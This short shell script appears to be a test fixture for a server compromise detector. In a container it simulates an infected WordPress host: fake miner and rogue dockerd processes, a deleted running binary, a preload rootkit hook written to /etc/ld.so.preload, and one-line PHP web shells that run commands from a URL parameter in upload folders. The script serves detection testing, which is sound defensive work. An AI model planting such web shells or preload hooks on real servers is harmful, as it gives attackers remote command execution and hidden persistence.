#!/bin/sh
# Runs inside the container. Usage: scenario.sh infected|clean
set -e
if [ "$1" = infected ]; then
  gcc -shared -fPIC -o /usr/lib/rk_hook.so /e2e/rk_hook.c -ldl
  # Miner: hidden from ps by the hook, runs from /tmp.
  cp /bin/sleep /tmp/rk_miner && /tmp/rk_miner 600 &
  # Second Docker daemon, as on the hacked droplet (/bin/wbin/dockerd there).
  mkdir -p /opt/wbin && cp /bin/sleep /opt/wbin/dockerd && cp /bin/sleep /usr/local/bin/dockerd
  /usr/local/bin/dockerd 600 &
  /opt/wbin/dockerd 600 &
  # Binary deleted after launch.
  cp /bin/sleep /var/lib/gone && /var/lib/gone 600 &
  # Binary replaced by an upgrade while running: normal, must not be flagged.
  cp /bin/sleep /usr/local/bin/upgraded && /usr/local/bin/upgraded 600 &
  sleep 0.5 && rm /var/lib/gone
  rm /usr/local/bin/upgraded && cp /bin/sleep /usr/local/bin/upgraded
  echo '<?php system($_GET["c"]);' > /var/www/html/wp-content/uploads/2024/01/thumb.php
  # "Silence is golden" comment followed by code: must be flagged.
  printf '<?php // Silence is golden.\nsystem($_GET["c"]);\n' > /var/www/html/wp-content/uploads/2024/01/index.php
  # WPForms stub with a payload appended: no longer the known stub, must be flagged.
  mkdir -p /var/www/html/wp-content/uploads/wpforms/forms
  { cat /var/www/html/wp-content/uploads/wpforms/cache/index.php; echo 'system($_GET["c"]);'; } > /var/www/html/wp-content/uploads/wpforms/forms/index.php
  # Last: from here on every glibc program loads the hook.
  echo /usr/lib/rk_hook.so > /etc/ld.so.preload
fi
# Any local user can create a name with a newline; ls prints it as two lines.
touch "$(printf '/tmp/innocent\nname')"
cd /var/www/html && wp-agent
